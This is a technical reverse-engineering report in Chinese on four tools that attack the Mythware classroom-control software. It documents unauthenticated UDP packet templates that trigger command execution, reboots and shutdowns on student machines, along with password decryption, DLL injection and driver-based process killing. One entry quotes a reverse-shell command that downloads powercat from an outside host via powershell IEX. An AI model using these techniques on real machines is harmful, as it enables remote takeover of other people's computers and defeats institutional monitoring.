# 四个反极域电子教室仓库逆向分析报告

分析时间：2026-12-05。仓库根：`D:\MyGitProjects\JiYuKiller\_src\repos\`。
行号引用格式：`相对路径:行号`。JiYuTrainer 源码为 GBK 编码，摘录均已转码。

---

## 0. 总览

| 仓库 | 语言/框架 | 定位 | 最新状态 |
|---|---|---|---|
| JiYuTrainer | C++(Win32) + 内核驱动 + Sciter UI | 常驻型极域对抗工具（注入DLL+驱动） | 已废弃(2020) |
| Jiyu_udp_attack | Python3 单文件 | 极域 UDP 协议重放攻击 PoC | v1.0–v1.5 |
| MythwareToolkit | C++ Win32 (MSYS2/MinGW) | 极域+学生机房管理助手双目标工具包 | v1.3.2 活跃(2026-11) |
| NoTopDomain | Python3+PyQt5 + C++ MinHook DLL | 极域对抗全家桶（GUI） | v3.0 |

四仓库共同的极域协议结论：**极域学生端 UDP 监听默认 4705 端口，对收到的指令包不做任何来源身份验证**，攻击者从任意 IP 直接发送教师端指令模板即可驱动学生机执行命令/重启/关机/弹消息。包内虽含"教师IP/教师端口/16字节token"字段，但学生端不校验。所有仓库使用同一套 4 个捕获自真实教师端的指令包模板（字节级一致，见 §6）。

---

## 1. JiYuTrainer（D:\MyGitProjects\JiYuKiller\_src\repos\JiYuTrainer）

### 1.1 语言/框架与构建
- **语言**：C++，VS2019 工程；界面用 Sciter（HTML/TIS），网络用 WinSock2，注入用 mhook/MemoryModule，更新器用 curl，解压用 XZip。作者 imengyu，MIT 许可。
- **工程组成**（子目录）：`JiYuTrainer`（主程序 Win32 API）、`JiYuTrainerDriver`（内核驱动 .sys，需 WDK8）、`JiYuTrainerHooks`（注入到 StudentMain.exe 的 DLL）、`JiYuTrainerUI`（Sciter 资源）、`JiYuTrainerUpdater`（curl 更新器）。
- **构建**：VS2019 打开 `.sln`，平台 **x86 Release**。README 明确"驱动为 32 位，64 位系统无法加载驱动"（`JiYuTrainer\DriverLoader.cpp:249-252`）。`Release/` 内含编译产物 `JiYuTrainer.exe`、`JiYuTrainerDriver.sys`、`JiYuTrainerUpdater.exe`。README 说明项目已废弃（2020），测试版本：极域 2010(5.01.64.942)、2015豪华、2016豪华(2.07.0.13488)，Windows 7–10。

### 1.2 功能清单
主界面（`JiYuTrainerUI\MainWindow.html`，GBK）三页签「设置/调试/关于」，8 个设置开关 + 按钮：

| 功能 | 说明 |
|---|---|
| 监控极域运行进程 | 定时检测 StudentMain.exe |
| 禁止极域运行进程 | 检测到即强杀 |
| 允许屏幕广播窗口置顶 | 广播窗置顶开关 |
| 禁止极域结束进程 | 拦截极域 TerminateProcess |
| 允许教师监视你的电脑 | 反监视开关（hook EncodeToJPEGBuffer） |
| 禁止极域关闭窗口 | 拦截 WM_CLOSE/窗口关闭 |
| 允许教师控制你的电脑 | 防控制开关 |
| 自动更新软件 | curl 检查更新 |
| 本窗口置顶 / 控制台和设置 / 电源控制 | 按钮 |
| 退出选项 | 「杀死极域退出」「分离极域退出(不推荐)」 |

其他窗口：`AttackWindow.html`（UDP 重放攻击，见 §1.3）、`ScanIPWindow.html`（局域网 ARP 扫描）、`HelpWindow.html`、`UpdaterWindow.html`。托盘常驻，热键回调。核心能力：**全屏广播转窗口化、破解极域卸载密码、强杀/启动极域、监控教师端远程命令、向同学机发消息/执行命令/重启关机**。

### 1.3 极域协议细节（UDP 重放）
- **端口**：学生端 UDP 监听端口由用户输入，UI 默认 **4705**（`JiYuTrainerUI\AttackWindow.html:149`：`<input id="input_target_port" ... value="4705" />`）。攻击窗口标题「极域电子教室数据包(udp)重放攻击」（同文件:140），并链接致谢 `github.com/ht0Ruial/Jiyu_udp_attack`（:180）。
- **指令模板**：`JiYuTrainer\JyUdpAttack.h:29-66` 定义 `UCHAR basePack[4][PACK_BUFFER_SIZE]`，4 个模板枚举 `BASE_PACK_MSG 0 / BASE_PACK_CMD 1 / BASE_PACK_REBOOT 2 / BASE_PACK_SHUTDOWN 3`（`JyUdpAttack.h:68-71`）；`SEND_BUFFER_SIZE 1024`、`PACK_BUFFER_SIZE 128`（:19-20）。模板字节与 Python 两仓库基本一致（差异见 §6）：
  - 4 模板共同头（前 0x3C）：
    - `@0x00` 魔数 `44 4D 4F 43`（"DMOC"）
    - `@0x04` `00 00 01 00`
    - `@0x08` DWORD 长度 = 总长-28（消息 0x39E / 命令 0x36E / 重启·关机 0x22A）
    - `@0x0C` 16 字节随机 token（JiYuTrainer 消息模板：`10 41 af fb a0 e7 52 40 91 dc 27 a3 b6 f9 29 2e 20`）
    - `@0x1C` `20 4E 00 00` = 教师端 UDP 端口 **20000**
    - `@0x20` 教师 IP（JiYuTrainer 全部模板为 `c0 a8 50 81` = 192.168.80.129，即捕获包时的真实教师机）
    - `@0x24` DWORD 长度 = 总长-41（与 @0x28 重复）
    - `@0x2C` flags：消息 `00 08 00 00`，命令/重启/关机 `00 02 00 00`
    - `@0x30` `00 00 00 00`
    - `@0x34` 指令类型：消息 `05`、命令 `0F`、重启 `13`、关机 `14`（重启/关机在 `@0x37` 另有 `10`）
- **写 payload 的位置**（`JiYuTrainer\JyUdpAttack.cpp`）：
  - 消息文本：`SendText()` 在 `basePack[BASE_PACK_MSG]` **偏移 56 (0x38)** 写入 UTF-16LE 文本（`JyUdpAttack.cpp:73`）
  - 执行命令：`SendCommand()` 在 `basePack[BASE_PACK_CMD]` **偏移 100 (0x64)** 写入命令 UTF-16LE（`JyUdpAttack.cpp:61`）。注意其 CMD 模板在 `@0x3C` 内置 `C:\Windows\system32\`（UTF-16LE），`@0x69` 内置 `cmd.exe`（UTF-16LE），偏移 100 落在两者之间的空档（与 Python 版"命令写在 0x242"布局不同）
  - 重启/关机：`SendReboot()`/`SendShutdown()` 直接整包发送模板（`JyUdpAttack.cpp:77-98`）
- **发送**：`SendThread()` 用 `socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP)` + `sendto()`，发送 `sizeof(task->data)` = **1024 字节**（`JyUdpAttack.cpp:104-141`），不做源 IP 伪造（无需伪造——学生端不校验来源）。
- **学生端 TCP 端口发现**：`CheckStudentMainTCPPortThread()` 用 `GetExtendedTcpTable(TCP_TABLE_OWNER_PID_ALL)` 枚举 StudentMain.exe PID 在 127.0.0.1 上的 TCP LISTEN 端口（`JyUdpAttack.cpp:142-203`），消息 `WM_MY_GET_SM_TICP_PORT_FINISH`(WM_USER+304) 回传，`NOT_FOUND_JY_PORT 0xFFFFA`（`JyUdpAttack.h:14-18`）。
- **局域网扫描**：`ScanNetworkIPThread()` 按 IP 范围 ARP（`GetMacByIP`，NetUtils）遍历（`JyUdpAttack.cpp:204-255`），消息 `WM_MY_SCAN_IP_FINISH/ADD`。
- **身份判定逻辑**：`TrainerWorker.cpp:631-675` `LocateStudentMain()` 用 `NtQuerySystemInformation(SystemProcessInformation)` 枚举进程名 `StudentMain.exe`，且**同目录必须存在 `LibTDMaster.dll` 才认定为真极域**。教师/学生身份本身不在包里校验——学生端收到即执行（README/Jiyu_udp_attack 结论）。

### 1.4 关键源码路径:行号摘录
- **协议模板常量**：`JiYuTrainer\JyUdpAttack.h:29-66`（`basePack[4][128]` 十六进制数组，头字节见 §1.3）；:68-71 枚举；:19-20 缓冲尺寸；:11-15 自定义消息 WM_USER+301~305。
- **极域定位**：`JiYuTrainer\TrainerWorker.cpp:586-598`（注册表 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\e-Learning Class V6.0` 的 `DisplayIcon` 值）；:612-619（6 个硬编码路径兜底）；:631-675（进程枚举 + LibTDMaster.dll 判定）。
- **杀进程**：`TrainerWorker.cpp:207-291`（`MOpenProcessNt`→`MTerminateProcessNt`，`STATUS_ACCESS_DENIED` 时走 `KForceKill` 驱动强杀）；`KernelUtils.cpp`（`DeviceIoControl(hKDrv, ...)`）。
- **驱动控制码**：`JiYuTrainer\IoCtl.h` — `CTL_KILL_PROCESS = CTL_CODE(FILE_DEVICE_UNKNOWN,0x900,...)`、`CTL_KILL_PROCESS_SPARE_NO_EFFORT 0x903`、`CTL_SUSPEND_PROCESS 0x908`、`CTL_RESUME_PROCESS 0x909`、`CTL_SHUTDOWN 0x90A`、`CTL_REBOOT 0x90B`、`CTL_INITSELFPROTECT 0x989E`（驱动级自保护）、`CTL_INITPARAM 0x989D`、`CTL_UNINIT 0x90d`、`CTL_CLIENT_QUIT 0x90c`（`KernelUtils.cpp` 调用点）。
- **驱动加载**：`JiYuTrainer\DriverLoader.cpp:226`（符号链接 `\\.\JKRK`）、:267（服务名 `"JiYuTrainerDriver"`）、:249-252（64 位直接失败）。
- **注入/卸载 DLL**：`TrainerWorker.cpp:804-841` `InjectDll()` = VirtualAllocEx+WriteProcessMemory+CreateRemoteThread(LoadLibraryW) 注入 `JiYuTrainerHooks.dll`；:842-888 `UnInjectDll()` = 远程 FreeLibrary。
- **密码破解**：`TrainerWorker.cpp:519-529`（老版明文 `HKLM\SOFTWARE\TopDomain\e-Learning Class Standard\1.00` 值 `UninstallPasswd`，格式 `Passwd[123456]`）；:537-546（新版 `HKLM\SOFTWARE\TopDomain\e-Learning Class\Student` 值 `Knock1` REG_BINARY）；:1145-1197 `UnDecryptJiyuKnock()` —— **先对每 4 字节 XOR `0x504C4345` 再 XOR `0x454C4350`，然后按首字节长度解码宽字符串**。
- **广播窗口化**：`TrainerWorker.cpp:1014`（黑屏窗标题 `"BlackScreen Window"`）、:1076-1080 `CheckWindowTextIsGb()`（标题含 广播/演示/共享 或等于"屏幕演播室窗口"）、:1032-1075 `FixWindow()` 改 GWL_STYLE/EXSTYLE。
- **注入 DLL 钩子**：`JiYuTrainerHooks\JiYuTrainerHooks.cpp:1059-1107` mhook 钩子安装表（SetWindowPos、MoveWindow、SetForegroundWindow、BringWindowToTop、DeviceIoControl、CreateFileA/W、SetWindowsHookExA、DeferWindowPos、SendInput、mouse_event、SetWindowLongA/W、ShowWindow、ExitWindowsEx、CreateProcessW/A、DwmEnableComposition、WinExec、CallNextHookEx、GetWindowDC、GetDesktopWindow、**EncodeToJPEGBuffer(反屏幕监视)**、UnhookWindowsHookEx、GetForegroundWindow、CreateDCW、EnableMenuItem、SetClassLongA/W、PostMessageW、SendMessageW、TerminateProcess、FilterConnectCommunicationPort）；:1568-1603 `hkSetWindowsHookExA()` 将极域的 WH_KEYBOARD_LL/WH_MOUSE_LL 钩子替换成自己的 LowLevelProc；:1179-1181 极域设备名 `\\.\TDNetFilter`、`\\.\TDKeybd`、`\\.\TDProcHook`；:1659 `\TDFileFilterPort`；:1932-1954 FindWindowEx `"TDDesk Render Window"`；:2087-2099 子类化 `JiYuTDDeskWndProc`。
- **主程序通信协议**：`TrainerWorker.cpp:125-201`（`hk:xxx` 教师命令显示、`ss:0`/`ss2:0`、`hkb:succ/immck/jyk:1|0`、`wcd`、`vback`）；:73-76,95-96（定时器 TIMER_RESET_PID 2s、TIMER_CK 默认 3100ms）。
- **互斥体**：`JiYuTrainer\App.cpp:402` `"JYTMutex"`。
- **网络驱动卸载**：`TrainerWorker.cpp:902-905` 停服务 `TDNetFilter`。

### 1.5 机房小助手/传奇/联想
**无**。全仓库仅提及极域电子教室（README:26 "本软件研发目的就是为了对抗极域电子教室"），未出现学生机房管理助手、联想传奇等任何其他软件。

### 1.6 杀进程/解除控制手法汇总
- 进程名：`StudentMain.exe`（同目录须有 `LibTDMaster.dll` 才杀）。
- 手法：用户态 `NtOpenProcess`/`NtTerminateProcess` → 失败走驱动 `\\.\JKRK` 的 `CTL_KILL_PROCESS(0x900)` 强杀；另有 `CTL_SUSPEND/RESUME_PROCESS`。
- 服务：安装 `JiYuTrainerDriver`（内核驱动，32位）；卸载极域网络限制 = 停服务 `TDNetFilter`。
- 互斥体：`JYTMutex`。
- 注册表：`...\e-Learning Class V6.0\DisplayIcon`（定位）、`...\TopDomain\e-Learning Class\Student\Knock1`（密码）。
- 控制解除：注入 DLL hook 极域全套 API（键盘/鼠标钩子、屏幕采集、进程结束、窗口关闭、创建进程）。

---

## 2. Jiyu_udp_attack（D:\MyGitProjects\JiYuKiller\_src\repos\Jiyu_udp_attack）

### 2.1 语言/构建
- **Python 3 单文件**（`Jiyu_udp_attack.py`，约 350 行），无第三方依赖（socket/struct/argparse 等标准库）。作者 ht0Ruial，版本 v1.0–v1.5。无构建过程，直接 `python Jiyu_udp_attack.py <参数>` 运行。
- 用法：`-ip`（单 IP / `1.2.3.4-56` 范围 / `/24` C段）、`-msg 文本`（发消息）、`-c 命令`（执行命令）、`-l`（发送次数）、`-t`（间隔秒，默认 22）、`-p`（目标端口，默认 **4705**）、`-e {r,s,g,nc,break,continue}`（重启/关机/取IP端口/反弹shell/脱离控制/恢复控制）。

### 2.2 功能清单
| 参数 | 功能 |
|---|---|
| `-msg` | 向学生机弹教师端消息框 |
| `-c` | 学生机执行任意命令（`cmd.exe /c <命令>`） |
| `-e r` / `-e s` | 学生机重启 / 关机 |
| `-e g` | 枚举本机 IP + 学生端监听端口（tasklist/netstat 正则提取） |
| `-e break` | 脱离教师控制：开防火墙、屏蔽 StudentMain.exe 联网 |
| `-e continue` | 恢复被屏蔽的 StudentMain.exe |
| `-e nc` | 反弹 shell（powershell 下载 powercat 回连） |
| `-l/-t/-p/-ip` | 批量轰炸：次数/间隔/端口/IP范围 |

### 2.3 协议细节
- `store = [[...],[...],[...],[...]]`（源码第 ~30-120 行，超长单行数组）保存 4 个捕获的教师端指令模板，字节级完整解析见 §6 协议表。要点：
  - 魔数 `DMOC`、教师端口 20000、教师 IP（消息模板 `192.168.80.129`、命令模板 `192.168.100.134`）、16B token、类型 05/0F/13/14。
  - 消息文本写入模板[0] **索引 56 (0x38)**（UTF-16LE）；命令文本写入模板[1] **索引 578 (0x242)**（UTF-16LE），模板内已含 `C:\Windows\system32\cmd.exe`（@0x3C）与 ` /c`（@0x23C）。
  - 命令包尾部（@0x37C）`01 00 00 00 01 00 00 00`。
  - 重启/关机包 @0x44 处 20 字节 blob：公共部分 `59 65 08 5e 06 5c ?? ?? ?? ?? a8 60 84 76 a1 8b 97 7b 3a 67`，差异 4 字节：重启 `cd 91 2f 54`、关机 `73 51 ed 95`；@0x58 `02 30 00 00`。
- **身份判定**：README 第 5 行原文——"因为极域的学生端没有对接收到的 udp 包做身份验证，导致我们可以构造特定的数据包让学生端来执行，从而实现命令执行攻击机房内上线的任意学生端机器"。**伪造源 IP 方式：不伪造**——学生端不校验来源 IP/端口，直接发即可；包内教师 IP 字段仅用于学生端回连。
- **心跳**：仓库未实现心跳包；`-t 22` 秒默认间隔源于极域学生端的"教师离线宽限期"（NoTopDomain 称之为 22 秒无敌时间）。
- `format_b4_send()`（源码:57-72）：逐字符转 UTF-16LE 小端两字节（先 low 后 high）。

### 2.4 关键源码路径:行号
- 模板数组 `store`：`Jiyu_udp_attack.py:30-120`（4 个 0xNN 数组，解析见 §6）。
- `format_b4_send`：:57-72；`pkg_sendlist`（-msg→索引56 / -c→索引578）：:120-140 区间（实现为对 `store` 副本按索引覆写）；`send`（UDP sendto，默认 p=4705, t=22）：:94-109 附近。
- `-e g`：:162-181（`tasklist | find "Student"` 取 PID → `netstat -ano` 正则提取 IP:端口）。
- `-e break`：:183-190 — `sc config MpsSvc start= auto` → `net start MpsSvc` → `netsh advfirewall set allprofiles state on` → `netsh advfirewall firewall set rule name="StudentMain.exe" new action=block`；`-e continue`：:192-194（`action=allow`）。
- `-e nc`：:197-217 — 随机端口，`powershell IEX (New-Object Net.WebClient).DownloadString('https://xss.pt/hYvg')` 下载 powercat 反弹 cmd。

### 2.5 机房小助手/传奇/联想
**无**。仅针对极域学生端。

### 2.6 杀进程/解除控制手法
- 不直接杀极域进程；脱离控制 = Windows 防火墙阻断 `StudentMain.exe` 出入站 + 启用 `MpsSvc` 服务。
- 反弹 shell 复用学生机 powershell（下载执行 powercat，URL `https://xss.pt/hYvg`）。

---

## 3. MythwareToolkit（D:\MyGitProjects\JiYuKiller\_src\repos\MythwareToolkit）

### 3.1 语言/框架与构建
- **C++ Win32 API**（gcc），无第三方 GUI 框架。源码 `src/{main,ui,utils,process,bypass,assistant,mythware,hooks,psd,floating}.cpp` + `include/{globals,version,floating,psd,ui}.h`（`DEV.md:31`）。
- **构建**（`DEV.md`）：MSYS2 ucrt64/mingw32 或 MinGW-w64；
  - `scripts\build.bat [x64|x86]`：gcc 编译，默认开 `-DUIACCESS_BUILD`，编译后自动 Authenticode 签名（`sign.ps1`/`sign.bat`）并安装根证书；
  - `Makefile`：`mingw32-make ARCH=x64|x86`，`NOSIGN=1` 跳过签名；
  - `scripts\build_portable.bat`：免签名便携版；`scripts\package.bat` 打包；`cert\deploy.bat` 部署到 `C:\Program Files\MythwareToolkit\`（UIAccess 版必须位于 Program Files + 签名 + 受信）。
  - 资源内嵌 `MeltdownDFC.exe`（冰点还原密码破解，资源 ID 2）与 `crdisk.exe`（保护系统删除，ID 3），运行时释放到 %TEMP% 并 `runas` 提权运行（`src\main.cpp:52-91`）。
  - 兼容 Win7（`-fexec-charset=UTF-8` + `UA()`/`AS()` UTF-8→ANSI 转换层，`include\globals.h`）；日志 `%TEMP%\MythwareToolkit{,_run,_crash}.log`。当前 v1.3.2（2026-11-22，`CHANGELOG.md`）。

### 3.2 功能清单（主面板按钮，`src\ui.cpp:23` 起）
| 功能 | 实现 |
|---|---|
| 杀掉学生机房管理助手 | `KillStudentAssistant()`（`src\assistant.cpp`） |
| 杀掉极域 / 恢复极域 | `ControlMythware()`（`src\mythware.cpp:144-192`） |
| 广播窗口化 | `ToggleBroadcastWindow()`（`src\mythware.cpp:135-142`） |
| 动态密码计算器 | `ShowPsdWnd()`（`src\psd.cpp`） |
| 一键解禁系统程序 | `UnlockSystemPrograms()`（`src\bypass.cpp:38-237`） |
| 重启资源管理器 | 杀 `explorer.exe`（`src\main.cpp:301-310`） |
| 解除极域网络限制 | `RemoveNetworkRestrictions()`（`src\bypass.cpp:239-282`） |
| 解除极域U盘限制 | `RemoveUSBRestrictions()`（`src\bypass.cpp:284-307`） |
| MeltdownDFC / crdisk | `RunEmbeddedExe(2/3)`（`src\main.cpp:340-341`） |
| 退出黑屏 | `ExitBlackScreen()`（`src\mythware.cpp:206-271`） |
| 显隐悬浮窗 / 置顶此窗口 | `ToggleFloatingWindow()` / 置顶线程 |
| 解鼠标锁 / 解键盘锁 | `src\main.cpp:326-339`（TDKeybd 驱动 ioctl） |
| 防止截屏 | `ApplyAntiCapture()` + 每秒重设 SetWindowDisplayAffinity（`src\main.cpp:312,359-362`） |
| 启用鼠标检测弹窗 | `ask` 开关（置顶询问） |

快捷键：**Alt+C 双击杀焦点窗口进程、Alt+W 最小化顶层窗口、Alt+B 唤起主界面**（`src\main.cpp:348-357`）。悬浮窗：左键面板/中键切换广播/右键菜单（`src\floating.cpp:252` 菜单含"杀机房助手"）。托盘图标文字"明天会更好"。启动参数 `-s/-S` 以 SYSTEM 权限运行（`src\main.cpp:529-542`，复制 lsass/winlogon 令牌 + CreateProcessWithTokenW）。防杀默认开启（`src\main.cpp:560`）。

### 3.3 协议细节（与极域交互的底层）
本仓库**不做 UDP 重放**，走驱动/消息层：
- **解键盘锁**：`CreateFile("\\\\.\\TDKeybd")` + `DeviceIoControl(hDevice, 0x220000, &bEnable=TRUE, 4, ...)`（`src\main.cpp:331-335`）——直接向极域键盘过滤驱动发控制码。
- **解除网络限制**：`CreateFile("\\\\.\\TDNetFilter")` + `DeviceIoControl(0x120014)`（`src\bypass.cpp:239-246`），再杀 `MasterHelper.exe`+`GATESRV.exe` 并停/删服务 `TDNetFilter`（:247-282）。
- **解除U盘限制**：软解禁 = `FilterConnectCommunicationPort(L"\\TDFileFilterPort")` + `FilterSendMessage`，`lpInBuffer[4] = {8,0,0,0}` 共 16 字节（`src\bypass.cpp:284-297`）；硬解禁 = 停/删服务 `TDFileFilter`（:298-307）。
- **广播窗口化**：`EnumWindowsProc` 找类名 `Afx:` 开头、标题 `屏幕广播` 或以 ` 窗口化屏幕` 结尾的窗口（`src\mythware.cpp:45-70`），然后 `PostMessage(hBdCst, WM_COMMAND, MAKEWPARAM(1004, BM_CLICK), 0)` —— **直接点击广播窗自身的"窗口化"按钮（控件 ID 1004）**（:135-142）。
- **极域进程识别**：`StudentMain.exe`，别名 {`StudentM.exe`, `StudentMain64.exe`, `Student.exe`, `MasterHelper.exe`}（`src\mythware.cpp:6-15`）。
- **极域卸载密码**：`HKLM\SOFTWARE\TopDomain\e-Learning Class\Student` 值 `knock1`（REG_BINARY），每 4 字节 XOR `0x50,0x43,0x4c,0x45` 再 XOR `0x45,0x4c,0x43,0x50`，隔字节取 ASCII（`src\mythware.cpp:17-43`）——与 JiYuTrainer/NoTopDomain 同一算法。

### 3.4 关键源码路径:行号
- 防杀 ACL：`src\process.cpp:28-111` `ToggleProcessProtection()`（GetSecurityInfo→SetEntriesInAclA **DENY PROCESS_TERMINATE, Everyone**→SetSecurityInfo）。
- 杀进程：`src\process.cpp:130-155` `KillProcess()`（`KILL_FORCE=1`：Thread32First/TerminateThread 全线程强杀；`KILL_DEFAULT=2`：OpenProcess+TerminateProcess）。
- 挂起/恢复：`src\process.cpp:171-175`（ntdll 的 `NtSuspendProcess`/`NtResumeProcess`，`InitNTAPI` :17-23）。
- 解禁注册表项：`src\bypass.cpp:38-237`（见 §3.6）。
- 机房助手：`src\assistant.cpp:8`（`HKLM\SOFTWARE\WOW6432Node\ZM软件工作室\学生机房管理助手` 的 `Version`）；:23（日志"机房助手版本"）。
- 随机窗口标题/托盘：`src\utils.cpp`（`RandomWindowTitle()`，每 2s 更换，`src\main.cpp:365`）。
- 防截屏：`SetWindowDisplayAffinity(hwnd, WDA_EXCLUDEFROMCAPTURE)`（`src\main.cpp:312,362`）；永久 WH_CBT 钩子对所有主线程弹窗自动防截屏（`src\main.cpp:217`）。
- 黑屏退出 4 级：`src\mythware.cpp:206-271`（SW_HIDE → HWND_BOTTOM+最小化 → VK_ESCAPE → 弹窗确认后杀 StudentMain）。
- 任务管理器启用技巧：`src\main.cpp:456`（`DisableTaskMgr=0` + 启动 taskmgr + PostMessage 0x7704 勾选置顶）。
- VB6 随机数复刻（推算机房助手守护进程名）：`include\globals.h` `VBRandomEngine`（m_rndSeed=327680，`Randomize`/`Rnd`）。

### 3.5 机房小助手/传奇/联想相关内容
**深度支持学生机房管理助手（ZM软件工作室）**，是四仓库中唯一完整反制"机房助手"的：
- 黑名单（`README.md:126-132`）：机房助手 v10.1 封杀文件名/窗口名/文件描述含 `vmware`、`VirtualBox`、`pchunter`、`JiYuTrainer.exe`、`fuckmythware`、`任务管理`、`进程`、`极域`、`吾爱破解`、`ProcessHacker`、`procexp`、`killcontrol`、`XueTr` 等的进程并蓝屏锁定；`toolkit_32-bits.exe` 被特判蓝屏 → 使用前须重命名。
- 临时密码算法（`README.md:134-141`，psd.cpp 实现）：v10.0 前 `"8"+16×(年×91+月×13+日×57)`；10.0~11.0 再 +11；11.0~11.06 `年×789+月×123+日×456+111`；11.06三版~12.0 `(月×159+日×357+计算机名末位ASCII×258)` 转 7 进制。
- 在线改密文（`README.md:143-179`）：C# DES（Key=`"C:\WINDOWS"`[0:8]，IV=[1:8]）加密新密码 → Base64 → 每字符 -10 → MD5 → hex → Substring(10)，写入 `HKEY_CURRENT_USER\Software:n`（REG_SZ）；期望输出 `8a29cc29f5951530ac69f4`。
- 守护进程名推算（`src\assistant.cpp`）：停 `zmserv` 服务；按版本用 VB6 Rnd(月×日) 生成 4-5 字符随机名进程并强杀；老版本固定后缀批量杀 `prozs.exe/przs.exe/jfglzs.exe/jfglzsp.exe/jfglzsn.exe`。
- 杀助手后停 `zmserv` 服务防关机（`CHANGELOG.md:220`）。
- **传奇/联想：无任何提及。**

### 3.6 杀进程/解除控制手法汇总
- 进程：`StudentMain.exe`、`MasterHelper.exe`、`GATESRV.exe`、机房助手守护进程（动态名）、`zmserv.exe`、`explorer.exe`（重启用）。
- 服务：停/删 `TDNetFilter`、`TDFileFilter`、`zmserv`。
- 注册表：`...\TopDomain\e-Learning Class\Student\knock1`（密码）；解禁见 §3.4 `bypass.cpp:38-237`——HKCU 策略清零（DisableCMD/DisableRegistryTools/DisableTaskMgr/DisableLockWorkstation/DisableChangePassword/DisableSwitchUserOption/NoRun/RestrictRun/NoLogOff/StartMenuLogOff/NoTrayContextMenu/NoFolderOptions/RestrictToPermittedSnapins、IE Zones 1803/2200）、HKLM usbstor Start=3 恢复（ControlSet001-003）、**IFEO 删 debugger 值**（taskkill/ntsd/tasklist/sethc/QQPCTray 等 20 项）、**hosts 删全部 127.0.0.1 行**（原子 .tmp+MoveFileEx）、HKLM Keyboard Layout Scancode Map 删除（恢复 Tab 键）。
- 防杀：ACL DENY PROCESS_TERMINATE；防截屏：WDA_EXCLUDEFROMCAPTURE + WH_CBT。
- 计划任务：未使用。

---

## 4. NoTopDomain（D:\MyGitProjects\JiYuKiller\_src\repos\NoTopDomain）

### 4.1 语言/框架与构建
- **Python 3 + PyQt5** 主程序（`NoTopDomain.py` v3.0，约 1949 行；界面 `.ui`+`Ui_*.py`），搭配 **C++ MinHook 辅助 DLL**（`libs/NTD*.cpp`，依赖 `libs/MinHook.x86.dll`/`libs/MinHook.h`）与内嵌二进制（`libs/b64.py` 以 base64 保存 `ntsd.exe`、`Tools.dll`、`NTDHooks.dll`、`NTDUIALoader.exe`、空壳 exe 等，运行时释放）。
- 构建：Python 直接运行（需 PyQt5、psutil、win32 系列）；C++ 部分 gcc 编译 `-shared` 产出 DLL（无独立构建脚本，随发布附带）。作者 LYXOfficial，发布渠道蓝奏云。测试版本：极域 2015 v4.0/5.0、2016 v6.0、2021 v6.0（2010 不保证）。

### 4.2 功能清单（README/HELP.md + 源码函数映射）
| 功能 | 实现函数（NoTopDomain.py） |
|---|---|
| 杀极域 / 启动极域 | `killTopDomain` (:1594-1648) |
| 挂起/恢复极域 | `hangTD` (:1565-1593) |
| 全屏广播解冻/恢复 | `unfreeze`/`reFreeze` |
| 解键盘/鼠标锁 | `enableKeyboard/enableMouse` (:1549-1564) → Tools.Unlock* |
| U盘限制解除 | `usbYes` (:1527-1537) `sc stop/start TDFileFilter` |
| 解除网站限制 | `websiteYes` (:1442-1475) 杀 gatesrv/masterhelper + 停 TDNetFilter/TDNetworkFilter |
| 拦截教师控制 | `unRemoteControl` (:776-807) 防火墙屏蔽 StudentMain.exe |
| 解除极域防杀钩子 | `unHook` (:872-918) 杀 prochelper + FreeLibrary LibTDProcHook |
| 屏蔽黑屏安静 | `noBlackScreen` 等 |
| 脱离远程关机 | `noShutDown` (:1422-1441) 替换极域目录 Shutdown.exe |
| 拦截极域操作/远程消息 | NTDHooks.dll（注入极域，弹窗询问） |
| 解工具限制/解除映像劫持 | `enableTools` (:1284-1312) / `noImg` (:1320-1338) |
| 重启资源管理器 | `restartExplorer` (:1313-1319) |
| 密码获取 | `ZB` (:1339-1371)，兜底 `mythware_super_password` |
| 卸载极域 | `uninstallTopDomain` (:919-930) 自动填卸载密码 |
| UDP 重放攻击 | `UDPAttack.py` + `attackCore.py` |
| 窗口管理 | 捕获(Ctrl+Alt+P)、置顶/隐藏/杀/改标题/托盘 |
| 快捷键 | ALT+M 显隐 / ALT+K 杀焦点 / ALT+H 隐藏窗口 / ALT+Y 置顶 / ALT+F 强制恢复广播 / ALT+Q 切换广播按钮 |

### 4.3 协议细节
- **UDP 重放**：`libs\attackCore.py:6-13` `store` 数组与 Jiyu_udp_attack **字节级完全相同**（4 模板，DMOC 头、教师端口 20000、教师 IP 192.168.80.129/192.168.100.134、类型 05/0F/13/14，解析见 §6）。`pkg_sendlist` :77-92（-msg→索引56、-c→索引578）；`send` :94-108（`socket.sendto`，默认端口 **p=4705**、间隔 **t=22** 秒）。GUI：`libs\UDPAttack.py`（多 IP 分号分隔、次数/间隔、关机/重启/执行命令/发送消息，窗口 SetWindowDisplayAffinity 0x11 防截屏 :20）。
- **API 级拦截（注入极域进程）**：`libs\NTDHooks.cpp`（321 行）MinHook 钩子：`CreateProcessA/W`(:25-76)、`WinExec`(:77-94)、`TerminateProcess`(:95-122)、`SendMessageA/W`(:123-183)、`PostMessageA/W`(:184-245)、`SetWindowPos`(:246-259)、`SetForegroundWindow`(:260-271)。配置 `%TEMP%\NTDHooksConfig`（第一整数=全自动拦截，第二整数=窗口控制）。行为：CreateProcess/WinExec 弹"极域正尝试执行以下命令，是否继续？"（explorer/TDChalk 放行）；TerminateProcess 弹"检测到极域正尝试杀掉该进程…要继续吗？"；WM_CLOSE 弹窗（StudentMain 放行）；SetWindowPos 把 HWND_TOPMOST 改 NOTOPMOST；SetForegroundWindow 直接返回 0。
- **身份判定**：README 说明同 Jiyu_udp_attack——学生端不验证 UDP 来源。22 秒"无敌时间"：教师离线/断连后学生端约 22 秒内仍不重新受控（发送间隔默认 22s 即利用此窗口）。README 另注：对方装了 NTD/JiYuTrainer 一类软件时重放会失效，且"关机命令权限要求很低，仍然有效"。

### 4.4 关键源码路径:行号
- 极域目录定位：`NoTopDomain.py:174-187`（`HKLM\SOFTWARE\WOW6432Node\TopDomain\e-Learning Class Standard\1.00` 的 `TargetDirectory`，失败读非 WOW6432Node）；:188-194（缺 MinHook.x86.dll 时复制到极域目录）。
- UDP 模板：`libs\attackCore.py:6-13`；格式化 :28-43；发送 :94-108。
- 密码解密：`libs\NTDTools.cpp` `GetMythwarePasswordFromRegedit`——`HKLM\SOFTWARE\[WOW6432Node\]TopDomain\e-Learning Class\Student` 值 `Knock`/`knock1`（REG_BINARY），每 4 字节 XOR `0x50,0x43,0x4c,0x45`→`0x45,0x4c,0x43,0x50`，写 `%TEMP%\NTDPwd.key`；`NoTopDomain.py:1339-1371` 读 `UninstallPasswd`（`Passwd[...]`）。
